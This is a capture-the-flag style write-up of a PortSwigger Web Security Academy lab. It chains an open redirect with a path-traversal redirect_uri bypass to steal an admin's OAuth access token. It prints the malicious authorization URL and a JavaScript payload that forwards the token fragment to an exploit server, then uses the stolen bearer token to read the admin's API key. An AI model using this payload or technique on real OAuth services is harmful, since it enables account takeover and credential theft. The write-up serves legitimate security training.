---
title: "OAuth Token Theft via Open Redirect | PortSwigger"
description: >-
  OAuth Token Theft via Open Redirect notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# OAuth Token Theft via Open Redirect

### Stealing OAuth Access Tokens via an Open Redirect

{% embed URL="https://portswigger.net/web-security/OAuth/lab-OAuth-stealing-OAuth-access-tokens-via-an-open-redirect" %}

**Lab objective**

This lab uses an incorrect validation of the `redirect_uri` parameter by the OAuth service. /
The objective is to use an open redirect present on the client application to **exfil the OAuth access token from the admin user** and then use it to recover its API key.

>  It is not possible to get the API key for the admin simply by connecting to its account via the client application.

**Identification of open redirection**

Open redirection is present in the browsing functionality between blog articles:

{% code overflow="wrap" %}
```bash
https://0a66000f03f1233d84d43b96004d00db.web-security-academy.net/post/next?path=/post?postId=6
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{5BB9BE58-1BCC-47FA-93A0-9BFBBE1554A5}.png" alt=""><figcaption></figcaption></figure>

By replacing the `path` parameter with an external URL, redirection is accepted:

{% code overflow="wrap" %}
```bash
https://0a66000f03f1233d84d43b96004d00db.web-security-academy.net/post/next?path=https://google.com
```
{% endcode %}

The browser is redirected, confirming the vulnerability.

<figure><img src="../../.gitbook/assets/{611943DD-31E0-4375-8D76-2F634B3464B2}.png" alt=""><figcaption></figcaption></figure>

**Analysis of OAuth flow**

When authenticating via OAuth, the following query is observed:

{% code overflow="wrap" %}
```http
GET /auth?client_id=w9ks0sk9enr3fnrxxj0e9&redirect_uri=https://0a66000f03f1233d84d43b96004d00db.web-security-academy.net/oauth-callback&response_type=token&nonce=-1202975070&scope=openid%20profile%20email
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{A1D7CE19-9A64-4B16-BDB5-B050EF9DAABF}.png" alt=""><figcaption></figcaption></figure>

The OAuth service rejects a fully external `redirect_uri`, but accepts an internal URL modified with path traversal.

{% code overflow="wrap" %}
```bash
https://0a66000f03f1233d84d43b96004d00db.web-security-academy.net/oauth-callback/../post/next?path=https://google.com
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{1709D5A9-8811-4102-9C60-2EEBB73EEA2B}.png" alt=""><figcaption></figcaption></figure>

**`redirect_uri` Validation Bypass**

Using `../` to exit the `/OAuth-callback` path, it is possible to string the open redirection:

{% code overflow="wrap" %}
```bash
GET /auth?client_id=w9ks0sk9enr3fnrxxj0e9&redirect_uri=https://0a66000f03f1233d84d43b96004d00db.web-security-academy.net/oauth-callback/..//post/next?path=https://exploit-0aa200b50306231684d83aca01e50063.exploit-server.net&response_type=token&nonce=-1202975070&scope=openid%20profile%20email
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{A97377DB-AF25-4EE9-BF43-F73F0743DFC1}.png" alt=""><figcaption></figcaption></figure>

This URL is accepted as `redirect_uri` by the OAuth provider.

**Malicious OAuth URL Construction**

The final URL sent to the victim is:

{% code overflow="wrap" %}
```bash
https://oauth-0a7c00d603ea23e0849f3991020c0078.oauth-server.net/auth?client_id=w9ks0sk9enr3fnrxxj0e9&redirect_uri=https://0a66000f03f1233d84d43b96004d00db.web-security-academy.net/oauth-callback/../post/next?path=https://exploit-0aa200b50306231684d83aca01e50063.exploit-server.net&response_type=token&nonce=-1202975070&scope=openid%20profile%20email
```
{% endcode %}

**Fragment problem (`#`)**

The URL fragment is **never sent to the server** during an HTTP request.<br>

<figure><img src="../../.gitbook/assets/{B7692BF9-D9CC-4F02-8CA6-C3FC24537514}.png" alt=""><figcaption></figcaption></figure>

JavaScript on the client side is required to capture the token.

<figure><img src="../../.gitbook/assets/{3DC13C12-FCE9-4AA0-9AB6-043EC4D8F0AB}.png" alt=""><figcaption></figcaption></figure>

**Token capture with JavaScript**

The following script is hosted on the Exploit Server and sent to admin:

```javascript
<script>
if (!document.location.hash) {
      window.location = 'https://oauth-0a7c00d603ea23e0849f3991020c0078.oauth-server.net/auth?client_id=w9ks0sk9enr3fnrxxj0e9&redirect_uri=https://0a66000f03f1233d84d43b96004d00db.web-security-academy.net/oauth-callback/../post/next?path=https://exploit-0aa200b50306231684d83aca01e50063.exploit-server.net/exploit&response_type=token&nonce=-1202975070&scope=openid%20profile%20email';
} else{
   window.location = '/?' + document.location.hash.substr(1);
}
</script>
```

<figure><img src="../../.gitbook/assets/{26FECF5A-61EB-41B4-B249-EDD1FA92A71D}.png" alt=""><figcaption></figcaption></figure>

* If no fragment is present, the victim is redirected to OAuth.
* If the fragment exists, the token is transmitted to the server via the query string.

<figure><img src="../../.gitbook/assets/{43ED8A36-E2E5-46F7-A7D2-C7B835386522}.png" alt=""><figcaption></figcaption></figure>

**OAuth Token Exploitation**

The stolen token allows you to question the `/me` point of the supplier OAuth:

```http
GET /me HTTP/2
Host: oauth-0a7c00d603ea23e0849f3991020c0078.oauth-server.net
Authorization: Bearer PcLy4bgYKmVTtff9jiY0AmymdyjUA3Or7xthOJTotyJ
```

<figure><img src="../../.gitbook/assets/{F972478F-7A0A-478D-9428-B4B66E4BFFDA}.png" alt=""><figcaption></figcaption></figure>

The answer contains the administrator account information, including the API key:

{% code overflow="wrap" %}
```http
{
"sub":"administrator",
"apikey":"d1tjcs2O4I1ts6yYdswOz2yu9bALstzG",
"name":"Administrator",
"email":"administrator@normal-user.net",
"email_verified":true
}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{2F03A321-24AF-4BD8-A322-EA3FEBB70F94}.png" alt=""><figcaption></figcaption></figure>
